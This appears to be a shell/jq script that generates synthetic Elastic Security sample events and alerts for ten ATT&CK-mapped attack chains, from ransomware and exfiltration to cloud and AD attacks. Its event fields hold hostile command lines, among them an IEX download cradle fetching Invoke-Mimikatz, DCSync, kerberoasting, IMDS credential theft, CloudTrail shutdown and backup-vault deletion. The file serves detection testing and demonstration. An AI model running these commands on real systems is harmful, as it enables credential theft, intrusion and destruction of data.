      {id:"TA0009",name:"Collection"};{id:"T1005",name:"Data from Local System"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"mysqldump",pid:3100,command_line:"mysqldump --all-databases --single-transaction -u root",parent:{name:"bash"}}, source:{ip:"10.20.2.12"}};
      "Full database dump by carol on fin-db-01 (SSH session coming from web-02) outside the backup window"),
    cal($c;1;"Archive Created in Temporary Directory";"sample-archive-tmp";"medium";47;
      "A compressed archive was created in a hidden directory under /tmp, a common data staging pattern.";
      {id:"TA0009",name:"Collection"};{id:"T1560.001",name:"Archive via Utility"};
      {event:{category:["file"],type:["creation"],action:"creation",module:"endpoint"}, process:{name:"tar"}, file:{name:"archive.tar.gz",path:"/tmp/.cache/archive.tar.gz"}};
      "tar archive of the database dump staged in /tmp/.cache"),
    cal($c;2;"Rclone Execution to External Storage";"sample-rclone-exec";"high";73;
      "rclone was used to copy a local file to a remote storage endpoint.";
      {id:"TA0010",name:"Exfiltration"};{id:"T1567.002",name:"Exfiltration to Cloud Storage"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"rclone",pid:3104,command_line:"rclone copy /tmp/.cache/archive.tar.gz remote:backup-bucket --transfers 8",parent:{name:"bash"}}};
      "rclone copy of the staged archive to an external bucket"),
    cal($c;3;"Large Outbound Data Transfer to Rare Destination";"sample-large-egress";"critical";99;
      "About 2.4 GB were sent to an external address never contacted before by this host.";
      {id:"TA0010",name:"Exfiltration"};{id:"T1041",name:"Exfiltration Over C2 Channel"};
      {event:{category:["network"],action:"connection_attempted",module:"endpoint"}, process:{name:"rclone"}, destination:{ip:"198.51.100.77",port:443}, network:{bytes:2576980377}};
      "2.4 GB uploaded from fin-db-01 to 198.51.100.77:443"),
    cal($c;4;"Indicator Removal: Staged Files Securely Deleted";"sample-shred-evidence";"medium";47;
      "Staged files were securely deleted right after the transfer to remove evidence.";
      {id:"TA0005",name:"Defense Evasion"};{id:"T1070.004",name:"File Deletion"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"shred",pid:3107,command_line:"shred -u /tmp/.cache/archive.tar.gz /tmp/.cache/customers_full.sql",parent:{name:"bash"}}};
      "shred of the archive and the dump on fin-db-01")
  ]};

# Chain 3: SSH brute force and persistence. Host web-02 (linux), user svc-deploy, source 198.51.100.5
def brute_ctx: ctx("web-02"; "linux"; "svc-deploy"; 30000; 2; [0,2,4,6,8,20,500,800,920,1100]; [8,20,500,800]);
def brute: brute_ctx as $c | {
  events: [
    (range(0;5) as $n | cauth($c;$n;"failure";"198.51.100.5")),
    cauth($c;5;"success";"198.51.100.5"),
    cproc($c;6;"useradd";"useradd -m -s /bin/bash -G sudo backup_svc";"bash"),
    cfile($c;7;"bash";"/etc/cron.d/sys-update"),
    cnet($c;8;"curl";"198.51.100.5";8080),
    cnet($c;9;"ssh";"10.20.1.11";22)
  ],
  alerts: [
    cal($c;0;"Multiple Failed SSH Logins from Single Source";"sample-ssh-bruteforce";"medium";47;
      "Many failed SSH authentications for the same account from one external address.";
      {id:"TA0006",name:"Credential Access"};{id:"T1110",name:"Brute Force"};
      {event:{category:["authentication"],type:["start"],action:"logged-in",outcome:"failure",module:"system"}, source:{ip:"198.51.100.5"}};
      "5 failed SSH logins for svc-deploy from 198.51.100.5"),
    cal($c;1;"Successful Login After Brute Force";"sample-ssh-success-after-bf";"high";73;
      "A successful SSH login from an address that just failed repeatedly.";
      {id:"TA0001",name:"Initial Access"};{id:"T1078",name:"Valid Accounts"};
      {event:{category:["authentication"],type:["start"],action:"logged-in",outcome:"success",module:"system"}, source:{ip:"198.51.100.5"}};
      "SSH login success for svc-deploy from 198.51.100.5 after failures"),
    cal($c;2;"New Privileged User Created";"sample-new-sudo-user";"high";73;
      "A new local account was created and added to the sudo group.";
      {id:"TA0003",name:"Persistence"};{id:"T1136.001",name:"Create Account: Local Account"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"useradd",pid:3206,command_line:"useradd -m -s /bin/bash -G sudo backup_svc",parent:{name:"bash"}}};
      "useradd of backup_svc with sudo rights on web-02"),
    cal($c;3;"Cron Job Added for Persistence";"sample-cron-persistence";"high";73;
      "A new cron job was dropped in /etc/cron.d that fetches content from an external address.";
      {id:"TA0003",name:"Persistence"};{id:"T1053.003",name:"Scheduled Task/Job: Cron"};
      {event:{category:["file"],type:["creation"],action:"creation",module:"endpoint"}, process:{name:"bash"}, file:{name:"sys-update",path:"/etc/cron.d/sys-update"}};
      "/etc/cron.d/sys-update created on web-02")
  ]};
# Chain 4: web server compromise. Host dmz-web-05 (linux), user www-data, attacker 203.0.113.99: exploit -> webshell -> shell -> SUID privesc -> reverse shell
def web_ctx: ctx("dmz-web-05"; "linux"; "www-data"; 23000; 3; [5,600,645,1065,1095,1500]; [0,5,600,1065,1095]);
def webshell: web_ctx as $c | {
  events: [
    cfile($c;0;"php-fpm";"/var/www/html/uploads/shell.php"),
    cproc($c;1;"sh";"sh -c id; uname -a; cat /etc/passwd";"php-fpm"),
    cproc($c;2;"find";"find / -perm -4000 -type f";"sh"),
    cproc($c;3;"python3";"python3 -c import os; os.setuid(0); os.system(\"/bin/bash\")";"sh"),
    cnet($c;4;"bash";"203.0.113.99";4444),
    cnet($c;5;"ssh";"172.16.10.2";22)
  ],
  alerts: [
    cal($c;0;"Web Application Exploit Attempt";"sample-web-exploit";"high";73;
      "A request matching a known remote code execution exploit pattern was sent to a public web application.";
      {id:"TA0001",name:"Initial Access"};{id:"T1190",name:"Exploit Public-Facing Application"};
      {event:{category:["network","web"],action:"access",module:"endpoint"}, source:{ip:"203.0.113.99"}, url:{path:"/uploads/upload.php"}};
      "RCE exploit pattern from 203.0.113.99 against dmz-web-05"),
    cal($c;1;"Web Shell Created in Web Root";"sample-webshell-created";"critical";99;
      "A script file was written under the web root by the web server process: possible web shell.";
      {id:"TA0003",name:"Persistence"};{id:"T1505.003",name:"Server Software Component: Web Shell"};
      {event:{category:["file"],type:["creation"],action:"creation",module:"endpoint"}, process:{name:"php-fpm"}, file:{name:"shell.php",path:"/var/www/html/uploads/shell.php"}};
      "shell.php created by php-fpm in /var/www/html/uploads"),
    cal($c;2;"Web Server Process Spawned a Shell";"sample-webserver-shell";"high";73;
      "The web server process started a command shell, typical of a web shell in use.";
      {id:"TA0002",name:"Execution"};{id:"T1059.004",name:"Unix Shell"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"sh",pid:3401,command_line:"sh -c id; uname -a; cat /etc/passwd",parent:{name:"php-fpm"}}};
      "php-fpm spawned sh on dmz-web-05"),
    cal($c;3;"Privilege Escalation via SUID Binary";"sample-suid-privesc";"high";73;
      "A process searched SUID binaries and then switched to uid 0.";
      {id:"TA0004",name:"Privilege Escalation"};{id:"T1548.001",name:"Setuid and Setgid"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"python3",pid:3403,command_line:"python3 -c import os; os.setuid(0); os.system(\"/bin/bash\")",parent:{name:"sh"}}};
      "python3 setuid(0) after SUID enumeration on dmz-web-05"),
    cal($c;4;"Reverse Shell Connection";"sample-reverse-shell";"critical";99;
      "An interactive shell opened an outbound connection to an external address on a non-standard port.";
      {id:"TA0011",name:"Command and Control"};{id:"T1095",name:"Non-Application Layer Protocol"};
      {event:{category:["network"],action:"connection_attempted",module:"endpoint"}, process:{name:"bash"}, destination:{ip:"203.0.113.99",port:4444}};
      "bash connected to 203.0.113.99:4444 from dmz-web-05")
  ]};

# Chain 5: Active Directory attack. Host ws-eng-12 (windows), user frank: Kerberoasting -> PsExec to the DC -> DCSync -> Domain Admins modified
def ad_ctx: ctx("ws-eng-12"; "windows"; "frank"; 13000; 4; [0,10,5410,5413,6313,6613,-90]; [0,5410,6313,6613]);
def adattack: ad_ctx as $c | {
  events: [
    cproc($c;0;"Rubeus.exe";"Rubeus.exe kerberoast /outfile:C:\\Users\\frank\\AppData\\Local\\Temp\\hashes.txt";"cmd.exe"),
    cfile($c;1;"Rubeus.exe";"C:/Users/frank/AppData/Local/Temp/hashes.txt"),
    cproc($c;2;"PsExec.exe";"PsExec.exe \\\\dc-01 -s cmd.exe";"cmd.exe"),
    cnet($c;3;"PsExec.exe";"10.0.5.10";445),
    cproc($c;4;"mimikatz.exe";"mimikatz.exe \"lsadump::dcsync /user:krbtgt\" exit";"cmd.exe"),
    cproc($c;5;"net.exe";"net group \"Domain Admins\" backup_adm /add /domain";"cmd.exe"),
    cauth($c;6;"success";"10.30.5.212")
  ],
  alerts: [
    cal($c;0;"Kerberoasting: Service Ticket Requests for Many SPNs";"sample-kerberoasting";"high";73;
      "A user requested service tickets with weak encryption for many service accounts in a short time.";
      {id:"TA0006",name:"Credential Access"};{id:"T1558.003",name:"Kerberoasting"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"Rubeus.exe",pid:3500,command_line:"Rubeus.exe kerberoast /outfile:hashes.txt",parent:{name:"cmd.exe"}}, source:{ip:"10.30.5.212"}};
      "Rubeus kerberoast by frank on ws-eng-12 (RDP session from fin-laptop-12)"),
    cal($c;1;"Remote Service Creation via PsExec";"sample-psexec";"high";73;
      "PsExec was used to run a command as SYSTEM on a domain controller.";
      {id:"TA0008",name:"Lateral Movement"};{id:"T1021.002",name:"SMB/Windows Admin Shares"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"PsExec.exe",pid:3502,command_line:"PsExec.exe \\\\dc-01 -s cmd.exe",parent:{name:"cmd.exe"}}, destination:{ip:"10.0.5.10",port:445}};
      "PsExec from ws-eng-12 to dc-01"),
    cal($c;2;"DCSync Replication Request from Non-DC Host";"sample-dcsync";"critical";99;
      "Directory replication was requested by a workstation, used to steal password hashes including krbtgt.";
      {id:"TA0006",name:"Credential Access"};{id:"T1003.006",name:"DCSync"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"mimikatz.exe",pid:3504,command_line:"mimikatz.exe \"lsadump::dcsync /user:krbtgt\" exit",parent:{name:"cmd.exe"}}};
      "DCSync of krbtgt from ws-eng-12"),
    cal($c;3;"User Added to Domain Admins Group";"sample-domain-admin-add";"critical";99;
      "A new account was added to the Domain Admins group outside of a change window.";
      {id:"TA0004",name:"Privilege Escalation"};{id:"T1098",name:"Account Manipulation"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"net.exe",pid:3505,command_line:"net group \"Domain Admins\" backup_adm /add /domain",parent:{name:"cmd.exe"}}};
      "backup_adm added to Domain Admins by frank")
  ]};
# Chain 6: critical-only (built on prebuilt rules whose severity is critical). Host adm-ws-03 (windows), user svc-vcenter:
# Invoke-Mimikatz -> ESXi set to accept unsigned installs over SSH -> malware -> ransomware
def crit_ctx: ctx("adm-ws-03"; "windows"; "svc-vcenter"; 35500; 5; [0,2,1802,1805,9005,9905,-120]; [0,1802,9005,9905]);
def critical: crit_ctx as $c | {
  events: [
    cproc($c;0;"powershell.exe";"powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString(\"http://203.0.113.42/Invoke-Mimikatz.ps1\"); Invoke-Mimikatz -DumpCreds";"explorer.exe"),
    cnet($c;1;"powershell.exe";"203.0.113.42";80),
    cproc($c;2;"plink.exe";"plink.exe root@esxi-prod-02 esxcli software acceptance set --level=CommunitySupported";"cmd.exe"),
    cnet($c;3;"plink.exe";"10.0.8.21";22),
    cfile($c;4;"powershell.exe";"C:/ProgramData/update_helper.exe"),
    cproc($c;5;"update_helper.exe";"update_helper.exe --encrypt-datastores";"powershell.exe"),
    cauth($c;6;"success";"10.0.0.50")
  ],
  alerts: [
    cal($c;0;"Invoke-Mimikatz Executed in Memory";"sample-invoke-mimikatz";"critical";99;
      "PowerShell downloaded and ran Invoke-Mimikatz to dump credentials from memory.";
      {id:"TA0006",name:"Credential Access"};{id:"T1003",name:"OS Credential Dumping"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"powershell.exe",pid:3700,command_line:"powershell.exe -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString(\"http://203.0.113.42/Invoke-Mimikatz.ps1\"); Invoke-Mimikatz -DumpCreds",parent:{name:"explorer.exe"}}, source:{ip:"10.0.0.50"}};
      "Invoke-Mimikatz -DumpCreds by svc-vcenter on adm-ws-03 (RDP session from app-staging-03)"),
    cal($c;1;"ESXi Host Set to Accept Unsigned Packages";"sample-esxi-unsigned";"critical";99;
      "The ESXi acceptance level was lowered over SSH, a step that precedes installing unsigned VIBs.";
      {id:"TA0005",name:"Defense Evasion"};{id:"T1562.001",name:"Disable or Modify Tools"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"plink.exe",pid:3702,command_line:"plink.exe root@esxi-prod-02 esxcli software acceptance set --level=CommunitySupported",parent:{name:"cmd.exe"}}, destination:{ip:"10.0.8.21",port:22}};
      "esxcli acceptance level lowered on esxi-prod-02 from adm-ws-03"),
    cal($c;2;"Malware Detected on Admin Workstation";"sample-malware-detected";"critical";99;
      "Endpoint protection detected a malicious executable dropped by PowerShell.";
      {id:"TA0002",name:"Execution"};{id:"T1204.002",name:"Malicious File"};
      {event:{category:["malware"],type:["info"],action:"detection",module:"endpoint"}, process:{name:"powershell.exe"}, file:{name:"update_helper.exe",path:"C:\\ProgramData\\update_helper.exe"}};
      "update_helper.exe detected as malware on adm-ws-03"),
    cal($c;3;"Ransomware Behavior Detected";"sample-ransomware-endgame";"critical";99;
      "A process showed ransomware behavior while encrypting datastore files.";
      {id:"TA0040",name:"Impact"};{id:"T1486",name:"Data Encrypted for Impact"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"update_helper.exe",pid:3705,command_line:"update_helper.exe --encrypt-datastores",parent:{name:"powershell.exe"}}};
      "update_helper.exe encrypting datastores from adm-ws-03")
  ]};
# Chain 7: cloud breach (mixed severities, those of the linked prebuilt rules). Host k8s-node-03 (linux), user deploy:
# container escape -> IMDS credentials -> IAM admin -> CloudTrail off -> backups deleted
def cloud_ctx: ctx("k8s-node-03"; "linux"; "deploy"; 10000; 6; [0,40,41,1241,1541,2441,-90]; [0,41,1241,1541,2441]);
def cloudbreach: cloud_ctx as $c | {
  events: [
    cproc($c;0;"nsenter";"nsenter --target 1 --mount --uts --ipc --net --pid -- bash";"runc"),
    cproc($c;1;"curl";"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/node-role";"bash"),
    cnet($c;2;"curl";"169.254.169.254";80),
    cproc($c;3;"aws";"aws iam attach-user-policy --user-name backup_svc --policy-arn arn:aws:iam::aws:policy/AdministratorAccess";"bash"),
    cproc($c;4;"aws";"aws cloudtrail stop-logging --name org-trail";"bash"),
    cproc($c;5;"aws";"aws backup delete-backup-vault --backup-vault-name prod-vault";"bash"),
    cauth($c;6;"success";"10.20.9.2")
  ],
  alerts: [
    cal($c;0;"Container Escape to Host via Nsenter";"sample-container-escape";"critical";99;
      "A process inside a container entered the host namespaces with nsenter, giving access to the node.";
      {id:"TA0004",name:"Privilege Escalation"};{id:"T1611",name:"Escape to Host"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"nsenter",pid:3600,command_line:"nsenter --target 1 --mount --uts --ipc --net --pid -- bash",parent:{name:"runc"}}, source:{ip:"10.20.9.2"}};
      "nsenter into PID 1 namespaces from a container on k8s-node-03 (SSH session from bastion-01)"),
    cal($c;1;"Cloud Credentials Stolen from Instance Metadata";"sample-imds-credentials";"critical";99;
      "The node IAM role credentials were requested from the instance metadata service by a shell process.";
      {id:"TA0006",name:"Credential Access"};{id:"T1552.005",name:"Cloud Instance Metadata API"};
      {event:{category:["network"],action:"connection_attempted",module:"endpoint"}, process:{name:"curl",pid:3601,command_line:"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/node-role",parent:{name:"bash"}}, destination:{ip:"169.254.169.254",port:80}};
      "IMDS role credentials read by curl on k8s-node-03"),
    cal($c;2;"AdministratorAccess Granted with Stolen Credentials";"sample-iam-admin-grant";"critical";99;
      "The stolen node role credentials were used to attach AdministratorAccess to a service user.";
      {id:"TA0004",name:"Privilege Escalation"};{id:"T1098.003",name:"Additional Cloud Roles"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"aws",pid:3603,command_line:"aws iam attach-user-policy --user-name backup_svc --policy-arn arn:aws:iam::aws:policy/AdministratorAccess",parent:{name:"bash"}}};
      "AdministratorAccess attached to backup_svc"),
    cal($c;3;"Cloud Audit Logging Disabled";"sample-cloudtrail-stopped";"critical";99;
      "The organization trail was stopped, blinding audit logging in the cloud account.";
      {id:"TA0005",name:"Defense Evasion"};{id:"T1562.008",name:"Disable or Modify Cloud Logs"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"aws",pid:3604,command_line:"aws cloudtrail stop-logging --name org-trail",parent:{name:"bash"}}};
      "CloudTrail org-trail stopped from k8s-node-03"),
    cal($c;4;"Production Backup Vault Deleted";"sample-backup-vault-deleted";"critical";99;
      "The production backup vault was deleted, destroying the recovery points.";
      {id:"TA0040",name:"Impact"};{id:"T1485",name:"Data Destruction"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"aws",pid:3605,command_line:"aws backup delete-backup-vault --backup-vault-name prod-vault",parent:{name:"bash"}}};
      "prod-vault deleted by deploy")
  ]};
# Chain 8: phishing on a Windows laptop. Host fin-laptop-12, user grace: mshta payload -> scheduled task -> UAC bypass -> Defender exclusion -> startup persistence
def phish_ctx: ctx("fin-laptop-12"; "windows"; "grace"; 16000; 7; [0,2,32,632,652,742,1042]; [2,32,632,652,742]);
def phishing: phish_ctx as $c | {
  events: [
    cproc($c;0;"mshta.exe";"mshta.exe http://203.0.113.150/invoice.hta";"OUTLOOK.EXE"),
    cnet($c;1;"mshta.exe";"203.0.113.150";80),
    cproc($c;2;"schtasks.exe";"schtasks.exe /create /tn OneDriveSync /tr C:\\Users\\grace\\AppData\\Roaming\\sync.exe /sc minute /mo 15";"mshta.exe"),
    cproc($c;3;"dllhost.exe";"dllhost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}";"svchost.exe"),
    cproc($c;4;"powershell.exe";"powershell.exe Add-MpPreference -ExclusionPath C:\\Users\\grace\\AppData\\Roaming";"sync.exe"),
    cfile($c;5;"sync.exe";"C:/Users/grace/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/sync.lnk"),
    cnet($c;6;"mstsc.exe";"10.30.4.112";3389)
  ],
  alerts: [
    cal($c;0;"Mshta Network Connection after Email Attachment";"sample-mshta-network";"medium";47;
      "mshta.exe, launched from Outlook, connected to an external address to fetch an HTA payload.";
      {id:"TA0002",name:"Execution"};{id:"T1218.005",name:"Mshta"};
      {event:{category:["network"],action:"connection_attempted",module:"endpoint"}, process:{name:"mshta.exe",pid:3800,command_line:"mshta.exe http://203.0.113.150/invoice.hta",parent:{name:"OUTLOOK.EXE"}}, destination:{ip:"203.0.113.150",port:80}};
      "mshta.exe from Outlook downloaded invoice.hta from 203.0.113.150"),
    cal($c;1;"Scheduled Task Created by a Script";"sample-schtask-persistence";"medium";47;
      "A scheduled task running every 15 minutes was created by a script interpreter.";
      {id:"TA0003",name:"Persistence"};{id:"T1053.005",name:"Scheduled Task"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"schtasks.exe",pid:3802,command_line:"schtasks.exe /create /tn OneDriveSync /tr C:\\Users\\grace\\AppData\\Roaming\\sync.exe /sc minute /mo 15",parent:{name:"mshta.exe"}}};
      "OneDriveSync task created by mshta.exe"),
    cal($c;2;"UAC Bypass via Elevated COM Interface";"sample-uac-bypass";"high";73;
      "A process used an elevated COM interface to run code without a UAC prompt.";
      {id:"TA0004",name:"Privilege Escalation"};{id:"T1548.002",name:"Bypass User Account Control"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"dllhost.exe",pid:3803,command_line:"dllhost.exe /Processid:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}",parent:{name:"svchost.exe"}}};
      "ICMLuaUtil elevation by sync.exe on fin-laptop-12"),
    cal($c;3;"Defender Exclusion Added via PowerShell";"sample-defender-exclusion";"medium";47;
      "A Microsoft Defender exclusion path was added from PowerShell for the malware directory.";
      {id:"TA0005",name:"Defense Evasion"};{id:"T1562.001",name:"Disable or Modify Tools"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"powershell.exe",pid:3804,command_line:"powershell.exe Add-MpPreference -ExclusionPath C:\\Users\\grace\\AppData\\Roaming",parent:{name:"sync.exe"}}};
      "Add-MpPreference exclusion for AppData\\Roaming"),
    cal($c;4;"Startup Folder Persistence via Unsigned Process";"sample-startup-persistence";"medium";47;
      "An unsigned process wrote a shortcut into the user startup folder.";
      {id:"TA0003",name:"Persistence"};{id:"T1547.001",name:"Registry Run Keys / Startup Folder"};
      {event:{category:["file"],type:["creation"],action:"creation",module:"endpoint"}, process:{name:"sync.exe"}, file:{name:"sync.lnk",path:"C:\\Users\\grace\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\sync.lnk"}};
      "sync.lnk dropped in the Startup folder")
  ]};

# Chain 9: M365/Entra identity attack (business email compromise). Host entra-sync-01 (on-prem Entra Connect server), user heidi, attacker 198.51.100.200:
# sign-in brute force -> impossible travel -> MFA bypass -> inbox forwarding rule -> mailbox permission delegated
def ident_ctx: ctx("entra-sync-01"; "cloud"; "heidi"; 2400; 8; [0,3,6,9,15]; [9,15,18,420,1500]);
def identity: ident_ctx as $c | {
  events: [
    (range(0;4) as $n | cauth($c;$n;"failure";"198.51.100.200")),
    cauth($c;4;"success";"198.51.100.200")
  ],
  alerts: [
    cal($c;0;"Entra ID Sign-in Brute Force";"sample-entra-bruteforce";"medium";47;
      "Many failed sign-ins for the same account from a single external address.";
      {id:"TA0006",name:"Credential Access"};{id:"T1110",name:"Brute Force"};
      {event:{category:["authentication"],type:["start"],action:"signin",outcome:"failure",module:"azure"}, source:{ip:"198.51.100.200"}};
      "4 failed Entra ID sign-ins for heidi from 198.51.100.200"),
    cal($c;1;"Impossible Travel Sign-in";"sample-impossible-travel";"medium";47;
      "Two successful sign-ins from distant locations in a time too short to travel.";
      {id:"TA0001",name:"Initial Access"};{id:"T1078.004",name:"Cloud Accounts"};
      {event:{category:["authentication"],type:["start"],action:"signin",outcome:"success",module:"azure"}, source:{ip:"198.51.100.200",geo:{country_name:"Romania"}}};
      "heidi signed in from Milan and from 198.51.100.200 (Romania) within 9 minutes"),
    cal($c;2;"Conditional Access MFA Bypass";"sample-mfa-bypass";"high";73;
      "A sign-in satisfied conditional access without MFA from an unusual user, client and ASN.";
      {id:"TA0006",name:"Credential Access"};{id:"T1556.006",name:"Multi-Factor Authentication"};
      {event:{category:["authentication"],type:["start"],action:"signin",outcome:"success",module:"azure"}, source:{ip:"198.51.100.200"}};
      "MFA requirement bypassed for heidi"),
    cal($c;3;"Inbox Forwarding Rule Created";"sample-inbox-forwarding";"high";73;
      "An inbox rule forwards every incoming message to an external mailbox.";
      {id:"TA0009",name:"Collection"};{id:"T1114.003",name:"Email Forwarding Rule"};
      {event:{category:["email"],type:["creation"],action:"New-InboxRule",module:"o365"}, source:{ip:"198.51.100.200"}};
      "Inbox rule forwarding all mail of heidi to an external address"),
    cal($c;4;"Mailbox Permission Delegated";"sample-mailbox-delegation";"medium";47;
      "Full access to the mailbox was delegated to another account.";
      {id:"TA0003",name:"Persistence"};{id:"T1098.002",name:"Additional Email Delegate Permissions"};
      {event:{category:["email"],type:["change"],action:"Add-MailboxPermission",module:"o365"}, source:{ip:"198.51.100.200"}};
      "FullAccess on heidi mailbox granted to an external-looking account")
  ]};

# Chain 10: container abuse and pivot. Host bastion-01 (linux), user ops: docker socket -> privileged container -> tunnel -> kill agent
def pivot_ctx: ctx("bastion-01"; "linux"; "ops"; 20000; 9; [0,120,180,182,482,-90,600]; [0,120,180,122,482]);
def pivot: pivot_ctx as $c | {
  events: [
    cproc($c;0;"curl";"curl --unix-socket /var/run/docker.sock http://localhost/containers/json";"bash"),
    cproc($c;1;"docker";"docker run --privileged -v /:/host -it alpine chroot /host sh";"bash"),
    cproc($c;2;"ssh";"ssh -N -R 2222:localhost:22 tunnel@203.0.113.99";"sh"),
    cnet($c;3;"ssh";"203.0.113.99";22),
    cproc($c;4;"kill";"kill -9 1423";"sh"),
    cauth($c;5;"success";"172.16.10.25"),
    cnet($c;6;"ssh";"10.20.6.43";22)
  ],
  alerts: [
    cal($c;0;"Docker Socket Enumeration";"sample-docker-socket-enum";"low";21;
      "A process queried the Docker socket directly to list containers.";
      {id:"TA0007",name:"Discovery"};{id:"T1613",name:"Container and Resource Discovery"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"curl",pid:3900,command_line:"curl --unix-socket /var/run/docker.sock http://localhost/containers/json",parent:{name:"bash"}}, source:{ip:"172.16.10.25"}};
      "curl against docker.sock on bastion-01 (SSH session from dmz-web-05)"),
    cal($c;1;"Privileged Container with Host Mount";"sample-privileged-container";"medium";47;
      "A privileged container with the host filesystem mounted was started.";
      {id:"TA0004",name:"Privilege Escalation"};{id:"T1611",name:"Escape to Host"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"docker",pid:3901,command_line:"docker run --privileged -v /:/host -it alpine chroot /host sh",parent:{name:"bash"}}};
      "docker run --privileged -v /:/host by ops"),
    cal($c;2;"Reverse SSH Tunnel to External Host";"sample-ssh-tunnel";"medium";47;
      "A reverse SSH tunnel was opened to an external server.";
      {id:"TA0011",name:"Command and Control"};{id:"T1572",name:"Protocol Tunneling"};
      {event:{category:["network"],action:"connection_attempted",module:"endpoint"}, process:{name:"ssh",pid:3902,command_line:"ssh -N -R 2222:localhost:22 tunnel@203.0.113.99",parent:{name:"sh"}}, destination:{ip:"203.0.113.99",port:22}};
      "ssh -R 2222 to 203.0.113.99"),
    cal($c;3;"Writable Docker Socket Privilege Escalation";"sample-docker-socket-privesc";"high";73;
      "A non-root user used the writable Docker socket to obtain root on the host.";
      {id:"TA0004",name:"Privilege Escalation"};{id:"T1068",name:"Exploitation for Privilege Escalation"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"docker",pid:3901,command_line:"docker run --privileged -v /:/host -it alpine chroot /host sh",parent:{name:"bash"}}};
      "root on bastion-01 via docker.sock by ops"),
    cal($c;4;"Security Agent Process Killed";"sample-agent-killed";"medium";47;
      "A process sent SIGKILL to the endpoint security agent.";
      {id:"TA0005",name:"Defense Evasion"};{id:"T1562.001",name:"Disable or Modify Tools"};
      {event:{category:["process"],type:["start"],action:"exec",module:"endpoint"}, process:{name:"kill",pid:3904,command_line:"kill -9 1423",parent:{name:"sh"}}};
      "kill -9 on the endpoint agent from bastion-01")
  ]};
def chain_defs: {ransomware:{events:events, alerts:alerts}, exfil:exfil, bruteforce:brute, webshell:webshell, adattack:adattack, critical:critical, cloudbreach:cloudbreach, phishing:phishing, identity:identity, pivot:pivot};
([($chains | split(","))[] as $n | chain_defs[$n]]) as $sel
  | ([$sel[].alerts[]]) as $chain_alerts
  | $chain_alerts as $al
  | (if $nalerts > 0 then [range(0; $nalerts) as $k | extra($k)] else [] end) as $ex
  |
def rtype: {query:["siem.queryRule","Custom Query Rule"], eql:["siem.eqlRule","Event Correlation Rule"], threshold:["siem.thresholdRule","Threshold Rule"],
  threat_match:["siem.indicatorRule","Indicator Match Rule"], machine_learning:["siem.mlRule","Machine Learning Rule"], new_terms:["siem.newTermsRule","New Terms Rule"],
  esql:["siem.esqlRule","ES|QL Rule"]};
# Replaces the synthetic rule metadata with the real prebuilt rule found in Kibana ($rules is keyed by the synthetic rule_id); the alert content stays the same; severity and risk score are those of the rule
def link: $rules[.kibana.alert.rule.rule_id] as $r | if $r == null then . else
    (rtype[$r.type] // rtype.query) as $t
    | .kibana.alert.rule |= (. + {name:$r.name, rule_id:$r.rule_id, uuid:$r.uuid, description:$r.description, type:$r.type,
        rule_type_id:$t[0], category:$t[1], tags:((($r.tags // []) + ["Sample Data"]) | unique)})
    | .kibana.alert.severity = $r.severity | .kibana.alert.risk_score = $r.risk_score
    | .kibana.alert.reason |= sub("^.* by "; "\($r.name) by ") end;
($sel[].events[] | {create:{_index:"logs-\(.event.dataset)-default"}}, .),
((($al + $ex) | map(link))[] | {create:{_index:$aidx}}, .)
JQ
}

# Synthetic alert (rule_id) -> search phrases for the real Elastic prebuilt rule (first phrase that matches wins), checked in this order
PREBUILT_MAP='sample-macro-execution|Suspicious MS Office Child Process|Office Child Process
sample-c2-beacon|Threat Intel IP Address Indicator Match|Indicator Match
sample-lsass-dump-ransomware|Potential Credential Access via LSASS Memory Dump|LSASS Memory Dump|LSASS
sample-shadow-copy-deletion|Volume Shadow Copy Deleted or Resized via VssAdmin|Volume Shadow Copy Deletion
sample-file-encryption|Ransomware - Detected|Ransomware
sample-ransom-note|Ransomware Behavior - Note|Ransomware Behavior|Ransom
sample-db-dump|Potential Database Dumping Activity|Database Dump
sample-archive-tmp|Sensitive Files Compression|Archive
sample-rclone-exec|rclone|Exfiltration
sample-large-egress|Potential Data Exfiltration Activity to an Unusual IP Address|Data Exfiltration
sample-shred-evidence|Shred|Potential Secure File Deletion via SDelete Utility|File Deletion
sample-ssh-bruteforce|Potential External Linux SSH Brute Force Detected|SSH Brute Force
sample-ssh-success-after-bf|Successful SSH Brute Force|SSH Brute Force
sample-new-sudo-user|User Account Creation|Account Creation
sample-cron-persistence|Cron Job Created or Changed|Cron Job
sample-web-exploit|Web Application Suspicious Activity|Web Application
